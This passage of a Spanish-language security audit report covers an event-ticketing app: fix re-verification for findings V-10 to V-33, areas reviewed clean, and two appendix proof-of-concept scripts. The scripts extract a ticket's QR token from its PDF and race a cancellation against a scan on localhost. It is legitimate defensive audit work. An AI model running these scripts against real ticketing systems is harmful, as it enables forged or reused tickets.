| **Estado** | Corregido (pendiente re-verificación).<br>• **Fallo del PDF:** `POST /ventas` responde 201 con `pdfPendiente: true` y lo registra como `BOLETO_PDF_FALLIDO`.<br>• **Endpoint nuevo:** `POST /boletos/:id/regenerar-pdf` rota el token de forma atómica (solo en estados no terminales) y regenera el PDF (`BOLETO_PDF_REGENERADO`).<br>• **Probado** en Postgres efímero.<br>• **Pendiente:** `POST /ventas` todavía devuelve `tokenValidacionHash`. |
| **Rama/commit del fix** | `fix/v22-regenerar-pdf` @ `08c5435` |


## 3.3 Re-verificación del lote 3 (2026-12-15)

La hizo `security-auditor` sobre el árbol con las 8 ramas fusionadas encima de `develop` @ `e167030`, con Postgres y MinIO efímeros. Ningún PoC original sigue funcionando y no se encontró forma de saltarse los fixes. Con todo fusionado pasan el backend (27 suites, 245 tests, lint y build) y el frontend (58 tests de vitest, lint y build). Solo hay conflictos entre V-10 y V-22, en `registrar-venta.use-case.ts`, en su spec y en `VentaExitoModal.tsx`. Las dos migraciones nuevas comparten el prefijo `20261215000000_`; renombrando la de V-10 a `…01_`, `migrate diff` no encuentra diferencias.

| ID | Veredicto | Observaciones |
|---|---|---|
| V-10 | Cerrado con observaciones | **Rechazado con 400:** el PoC original y los valores negativos, decimales, mayores de 1000 o en arreglo.<br>**Cortesía:** el escaneador recibe 403.<br>**Cálculo:** sin error de coma flotante; el desbordamiento da 409.<br>**Abierto:** V-27 y V-28. |
| V-16 | Cerrado con observaciones | **Con el reingreso apagado:** 10 de 10 salidas simultáneas se rechazan.<br>**Con límite 1:** 1 salida válida de 15, y después solo entra 1 persona.<br>**Abierto:** V-27. El límite cuenta escaneos de salida, no personas, así que un boleto de N personas con límite 1 admite hasta 2N entradas. Es por diseño. |
| V-22 | Cerrado con observaciones | **Fallo del PDF:** 201 con `pdfPendiente`.<br>**Regenerar:** el escaneador recibe 403 y los boletos terminales 409; el token viejo deja de valer.<br>**Abierto:** V-26. Se puede regenerar aunque el boleto ya tenga PDF, y eso revoca el QR del comprador (queda en la bitácora). |
| V-24 | Cerrado | En la carrera entre cancelar y bloquear siempre hay un 200 y un 409. |
| V-23 | Cerrado | En altas y ediciones simultáneas solo una gana; las demás reciben 409. Ver V-30. |
| V-25 | Cerrado | Funciona con `next start` y con standalone; los PDF y los logos conservan su Content-Type y su Content-Disposition. |
| V-13 | Cerrado con observaciones | Más de 15 variantes de origen y de Content-Type se bloquean. Solo pasan casos que un navegador no puede producir, como un `X-Forwarded-Host` falsificado por el propio cliente. |
| V-17 | Cerrado | Ninguna de las 16 filas de `LOGIN_FALLIDO` contiene la contraseña y el tiempo sigue constante. Ver V-29. |

**Detalle de los nuevos:**
- **V-26:**
  - Dónde: `regenerar-pdf-boleto.use-case.ts:47,58`. La clave del PDF es fija (`boletos/${folio}.pdf`) y `asignarPdfUrl` escribe sin condición.
  - Prueba: con 5 regeneraciones simultáneas, el QR resultó inválido en 5 de 12 intentos.
  - Fix: que `asignarPdfUrl` solo aplique si el hash sigue siendo el de esta regeneración.
- **V-27:**
  - Dónde: `ventas.dto.ts:45-46` y `eventos.dto.ts:72,123`. La causa es `enableImplicitConversion` (`main.ts:31`), que hace `Boolean("false") === true`.
  - Fix: `@Transform(({ obj, key }) => obj[key])` antes de `@Equals(true)` o `@IsBoolean()`.
- **V-28:**
  - Dónde: `editar-evento.use-case.ts:22`.
  - Fix: registrar `EVENTO_PRECIO_CAMBIADO` con el valor anterior y el nuevo.
- **V-29:** pasar `contexto.ipAddress` a la bitácora de esas acciones, y filtrar la respuesta de `POST /ventas` con el mismo mapeo que usa `/boletos`.
- **V-30:**
  - Dónde: `usuario.prisma.repository.ts:21`.
  - Fix: normalizar el email a minúsculas en los DTO.


**Integración del lote 3 (2026-12-15, solo local, todavía sin push):** las 8 ramas entraron en `develop` con cherry-pick y quedaron en `c4e5e2b`.
- **Migración de V-10:** se renombró a `20261215000001_venta_snapshot_precio` para que no compartiera prefijo con la de V-16.
- **Conflicto V-10 + V-22:** se resolvió con la guía del auditor. Además, si falla la bitácora de una venta sin cobro después del commit, se registra en el log en vez de responder 500 (test agregado).
- **Verificación:** backend con 27 suites y 246 tests; frontend con 58 tests, `npm audit` en 0 y build.
- **Siguiente paso:** el push espera a que se corrijan V-26 a V-30.


## 3.4 Re-verificación del lote 4 (V-26 a V-30, 2026-12-15)

La hizo `security-auditor` sobre las 5 ramas aplicadas encima de `develop` @ `c4e5e2b`, con Postgres y MinIO efímeros.

| ID | Veredicto | Evidencia |
|---|---|---|
| V-27 | Cerrado | En `esCortesia`, los valores `"false"`, `"true"`, `1`, `[true]` y `{}` dan 400. En `permiteReingreso`, `"false"`, `0`, `"0"` y `[false]` también dan 400. El valor `true` real sigue funcionando. Residual: `precioBase: ""` o `false` se convierte en 0 (solo puede hacerlo un admin; se corrige en `fix/v27b-precio-crudo`). |
| V-26 | Cerrado | En 32 rondas de 5 y 10 regeneraciones simultáneas, siempre un 201 y el resto 409. Ninguno de los 32 QR finales resultó inválido. Las regeneraciones que pierden dejan filas `BOLETO_PDF_FALLIDO` (ruido) y PDF huérfanos con el token ya revocado, así que no tienen impacto. |
| V-28 | Cerrado | La secuencia bajar el precio, vender y revertir deja dos filas `EVENTO_PRECIO_CAMBIADO` con usuario e IP. |
| V-29 | Cerrado | Toda la bitácora nueva lleva la IP real. Ni `POST /ventas`, ni regenerar PDF, ni 17 GET, ni el CSV exponen `tokenValidacionHash`. |
| V-30 | **Rechazado** | Las mayúsculas, los espacios y el signo Kelvin dan 409 y el login mantiene el tiempo constante, pero la corrección abre **V-31**. Además dejaba pasar homoglifos (`ADMİN@`, `ａdmin@`). |

**Integración:** V-26, V-27, V-28 y V-29 entraron en `develop` (local) y quedaron en `68bf8d3`, con un ajuste de dos líneas en el spec de regenerar PDF (pasar la IP). V-30 se rehace en `fix/v30-email-normalizado`:
- Normaliza el email con trim, NFKC y minúsculas.
- Rechaza la parte local que no sea ASCII.
- Vuelve a la búsqueda exacta, sin `ILIKE`.
- El seed también normaliza los emails.

**Residual de V-18:** `PATCH /eventos/:id` con `nombre: null` o `fecha: null` da 500. Se corrige en `fix/v18b-null-en-patch`.


## 3.5 Cierre de V-30 / V-31 y residuales (2026-12-15)

`security-auditor` re-verificó tres ramas: `fix/v30-email-normalizado` (`f11ceca`), `fix/v27b-precio-crudo` (`13583ff`) y `fix/v18b-null-en-patch` (`09b15dc`). Las tres quedaron **cerradas**:
- **V-30 y V-31:**
  - Con la contraseña del admin, `%@`, `a_min@` y `adm%@` dan 401.
  - `pepe_v30@` se puede dar de alta aunque exista `pepexv30@`.
  - Las variantes por mayúsculas, espacios, ancho completo o el signo Kelvin dan 409 al dar de alta y entran bien al hacer login.
  - Los homoglifos en la parte local dan 400.
  - El tiempo del login sigue constante (mediana de 248 a 256 ms).
  - Los 5 DTO que reciben un email llevan el decorador.
- **V-27b:** `precioBase` con `""`, `false`, `"100"`, `[]` o `{}` da 400; el formulario del frontend sigue funcionando.
- **V-18b:** `null` en un campo NOT NULL de un PATCH da 400 y no aparece ningún 500.

**Antes de desplegar se comprobó** que en PRE y PRO no hay ningún email sin normalizar (aplicando NFKC, minúsculas y trim) ni con caracteres no ASCII, así que no hacía falta migrar datos.

**Integración:** las tres ramas entraron en `develop` (`435c0cb`) junto con V-26 a V-29. El único conflicto, en `usuarios.dto.ts`, se resolvió combinando `ValidateIf`, `NormalizarEmail` e `IsEmail(EMAIL_ASCII)`. Pasan el backend (30 suites y 390 tests) y el frontend (58 tests, `npm audit` en 0 y build). Se desplegó en PRE, donde quedan aplicadas las 5 migraciones, y `main` avanzó con fast-forward a `435c0cb`.

**Observación de UI (no es de seguridad):** con el campo vacío, el formulario de evento manda `precioBase: undefined`, así que desde la UI no se puede quitar un precio ya puesto. Ya pasaba antes.


## 3.6 Cierre de V-32 y V-33 con el sprint S0 (2026-12-15)

- **V-32:** el dominio del email debe ser ASCII después de normalizarlo (`@IsAscii`). Se rechazan la "а" cirílica, la "é", el espacio de ancho cero y `İ`, también en ventas y en login.
- **V-33:** `fecha` solo acepta RFC 3339 con zona obligatoria y un día que exista en el calendario. Además, el instante en UTC tiene que caer entre 2000 y 2100, porque `9999-12-31T23:59:59-14:00` caía en el año 10000 y daba 500 (lo encontró la re-verificación). Con eso, ningún formato raro llega a un 500.
- **Integrados** en `develop` y `main` @ `fc0647a`, junto con S0 (guard global y rol creador con propiedad).
- **Todos los hallazgos de la auditoría (V-01 a V-33) quedan cerrados.**

**Observación técnica (no es de seguridad):** en local, la cadena de verificación del `CLAUDE.md` deja `apps/backend/dist/` vacío aunque `npm run build` termina con código 0. El orden es este:
1. `tsc --noEmit -p tsconfig.build.json`, con `incremental: true`, actualiza `tsconfig.build.tsbuildinfo`.
2. `nest build` borra `dist/` (`deleteOutDir`) y, como el tsbuildinfo dice que no hay cambios, no emite nada.

Las imágenes de Docker compilan desde cero y no se ven afectadas. Se puede arreglar aparte con `"tsBuildInfoFile"` distinto para `--noEmit`, o quitando `incremental` del build.

---

## 4. Revisado sin hallazgos

- **Token del QR:** 32 bytes de `randomBytes` (256 bits) y solo su SHA-256 en BD (`token-validacion.vo.ts:13-20`). Un token alterado da `Invalido`. Al ser un valor aleatorio de 256 bits no necesita firma HMAC. El folio y el UUID no sirven para autenticar.
- **Doble entrada concurrente:** 6 escaneos simultáneos dieron 1 `Valido` y 5 `YaUtilizado`. El CAS funciona (`boleto.prisma.repository.ts:77-78`); su hueco frente a la cancelación está en V-07.
- **JWT:**
  - Un token con `alg: none` recibe 401.
  - En producción se exigen secretos distintos, de al menos 32 caracteres y que no sean los de ejemplo (`validar-env.ts:33-52`).
  - El access dura 15 minutos.
  - El rol y el `tokenVersion` se leen de la BD en cada petición (`jwt-access.strategy.ts:27-32`).
  - Restablecer la contraseña, cambiar el rol y desactivar sí invalidan las sesiones.
- **Control de acceso por rol:**
  - El escaneador recibe 403 en `/ventas`, `/boletos`, `/boletos/:id/pdf`, `/dashboard`, `/reportes/exportar`, `/escaneos`, `/usuarios/*`, `/auditoria`, `PATCH /eventos/:id` y `PATCH /boletos/:id/cancelar`.
  - El admin recibe 403 en `/auditoria` y en `cambiar-rol`.
  - El escaneador sí puede ver los GET de eventos, que exponen `precioBase` y `creadoPorId`. Es informativo, no un hallazgo.
- **IDOR por propietario:** no aplica al modelo actual de "staff único", en el que todos los admins gestionan todo por diseño documentado. Hará falta cuando haya creadores de eventos.
- **Asignación masiva:** `rol`, `rolId`, `activo` o `tokenVersion` en el body → 400 (`forbidNonWhitelisted`).
- **Inyección SQL:** no hay `$queryRaw`, `$executeRaw` ni variantes `*Unsafe`; todo pasa por Prisma.
- **XSS almacenada:** un evento con `<img onerror>` y `<script>` en nombre y descripción se guarda tal cual, pero no se ejecuta. React escapa la salida, no hay `dangerouslySetInnerHTML` y pdfkit escribe texto plano.
- **Subida de imágenes:**
  - Se valida por magic bytes, solo JPG/PNG, y deben coincidir con el mimetype (`shared/imagen.util.ts:25-31`).
  - El nombre es un `randomUUID()` y el límite es de 5 MB.
  - Multer corre después de los guards, así que solo sube un admin.
- **MinIO:** el bucket es privado (GET y LIST anónimos → 403). En producción se rechaza la credencial `minioadmin` (`validar-env.ts:46-49`).
- **CORS:** origen fijo (`http://localhost:3000` en local, `https://${PUBLIC_HOSTNAME}` en el stack). Un Origin ajeno no se refleja.
- **Swagger:** solo se publica si `NODE_ENV !== 'production'` (`main.ts:38`), y en el stack PRE/PRO `NODE_ENV: "production"` (`docker-compose.stack.yml:26`).
- **Mensajes de error:** el filtro global no devuelve el stack ni detalles internos (`http-exception.filter.ts:13-31`).
- **Exposición de red:** en el stack, backend, Postgres, MinIO y Caddy no publican puertos. Falsear la IP con XFF contra `:3001` solo es posible en local.
- **SSRF en el proxy BFF:** el host de destino es fijo (`BACKEND_URL`); los segmentos de la URL solo afectan a la ruta.
- **Contraseñas:** bcrypt con costo 12; la temporal de restablecimiento tiene 48 bits aleatorios.
- **Secretos en git** (28 commits, todas las ramas):
  - No aparecen claves privadas, `AKIA`, `sk_live`, tokens de túnel, `ghp_` ni `github_pat_`.
  - Solo hay plantillas `*.example`, valores de desarrollo conocidos y la clave pública de desarrollo de Azurite (commits `86fa5a0` y `b8c9b09`, ya eliminada).
  - `.env` está ignorado.
- **Bitácora:** `AuditInterceptor` guarda `detalles: null`, y no hay contraseñas en `detalles` (0 filas con `password`).
- **Dependencias del backend** (`npm audit --omit=dev`: 2 críticas, 14 altas, 13 moderadas): ninguna alcanzable de forma relevante.
  - `tar` solo se usa en la instalación (`bcrypt` → `node-pre-gyp`).
  - `proxy-addr` (GHSA-jqcg-44mw-7w3h) solo afecta a `trust proxy` configurado por subred; aquí se usa por número de saltos.
  - El DoS de `body-parser` con cuerpos comprimidos no llega en producción, porque el BFF no reenvía `Content-Encoding`.
  - El DoS de `multer` solo lo alcanza un admin autenticado.
  - `lodash`, `js-yaml`, `unzipper` y `query-string` llegan por Swagger, exceljs (solo escritura) y minio, sin entrada controlada por el atacante.
  - Conviene planificar la actualización (NestJS 10 → 11+, `minio`, `exceljs`).
- **Exposición de `tokenValidacionHash`:** aparece en las respuestas de `POST /ventas` y `/boletos`. Es informativo: es el hash de un secreto de 256 bits y no permite falsificar boletos, pero conviene quitarlo de los DTO de respuesta.
- **No aplica:**
  - Pagos y webhooks (firma, idempotencia, replay): la funcionalidad no existe (0 coincidencias de `stripe|mercadopago|paypal|webhook|payment`).
  - Aforo por evento y tipos de boleto: tampoco existen.

## 5. Datos de prueba que quedaron en la BD local

- Usuarios: `poc-admin2@rave.local` (admin), `poc-esc@rave.local` (escaneador, con la contraseña cambiada en V-06) y `csrf-poc@rave.local` (escaneador).
- Eventos `Evento PoC <img…>` (cerrado) y `Evento PoC B`, con sus ventas y boletos de prueba, incluida la venta huérfana `Folio PoC 3`.
- El email y el nombre del super_admin, y el `logoUrl` del evento PoC, se restauraron.
- No se reinició ni recreó ningún contenedor. Los scripts temporales y el perfil de Edge se borraron.

---

## Apéndice A — Extraer el token del QR de un PDF (`qr.js`)

```js
// ZXING=<ruta a apps/frontend/node_modules/html5-qrcode/third_party/zxing-js.umd.js> node qr.js boleto.pdf
const fs = require('fs'), zlib = require('zlib'); const ZX = require(process.env.ZXING);
const buf = fs.readFileSync(process.argv[2]), s = buf.toString('latin1'), re = /(\d+) 0 obj\s*<<([\s\S]*?)>>\s*stream\r?\n/g;
let m; while ((m = re.exec(s))) {
  const d = m[2]; if (!/\/Subtype \/Image/.test(d) || !/DeviceRGB/.test(d)) continue;
  const w = +d.match(/\/Width (\d+)/)[1], h = +d.match(/\/Height (\d+)/)[1], len = +d.match(/\/Length (\d+)/)[1];
  const raw = zlib.inflateSync(buf.subarray(m.index + m[0].length, m.index + m[0].length + len)); if (raw.length !== w * h * 3) continue;
  const lum = new Uint8ClampedArray(w * h); for (let i = 0; i < w * h; i++) lum[i] = (raw[3*i] + raw[3*i+1] + raw[3*i+2]) / 3;
  try { console.log(new ZX.QRCodeReader().decode(new ZX.BinaryBitmap(new ZX.HybridBinarizer(new ZX.RGBLuminanceSource(lum, w, h)))).getText()); } catch {}
}
```
Salida: `{"uuid":"<id del boleto>","token":"<64 hex>"}`. Se verificó que `sha256(token)` coincide con `Boleto.tokenValidacionHash`.

## Apéndice B — Carrera cancelar vs escanear (V-07)

```js
// Requiere A, E (tokens), EV (evento activo) y qr.js; 5 iteraciones
const { execFileSync } = require('child_process'), fs = require('fs'), B = 'http://localhost:3001';
const req = (t, m, p, b) => fetch(B + p, { method: m, headers: { Authorization: 'Bearer ' + t, 'Content-Type': 'application/json' }, body: b && JSON.stringify(b) });
(async () => { for (let i = 0; i < 5; i++) {
  const v = await (await req(A, 'POST', '/ventas', { eventoId: EV, nombreComprador: 'Race PoC', cantidadPersonas: 2 })).json();
  fs.writeFileSync('t.pdf', Buffer.from(await (await req(A, 'GET', `/boletos/${v.boleto.id}/pdf`)).arrayBuffer()));
  const qr = JSON.parse(execFileSync('node', ['qr.js', 't.pdf']).toString());
  const r = await Promise.all([req(A, 'PATCH', `/boletos/${qr.uuid}/cancelar`).then(x => x.status),
                               req(E, 'POST', '/escaneos/validar', { uuid: qr.uuid, token: qr.token }).then(async x => (await x.json()).resultado)]);
  const b = (await (await req(A, 'GET', `/boletos?eventoId=${EV}`)).json()).find(x => x.id === qr.uuid);
  console.log(r, b.estado, b.personasIngresadas);
} })();
```
Resultado observado: `[200,"Valido"]` en las 5 iteraciones. Estado final: `Cancelado 0` una vez y `Utilizado 2` cuatro veces.
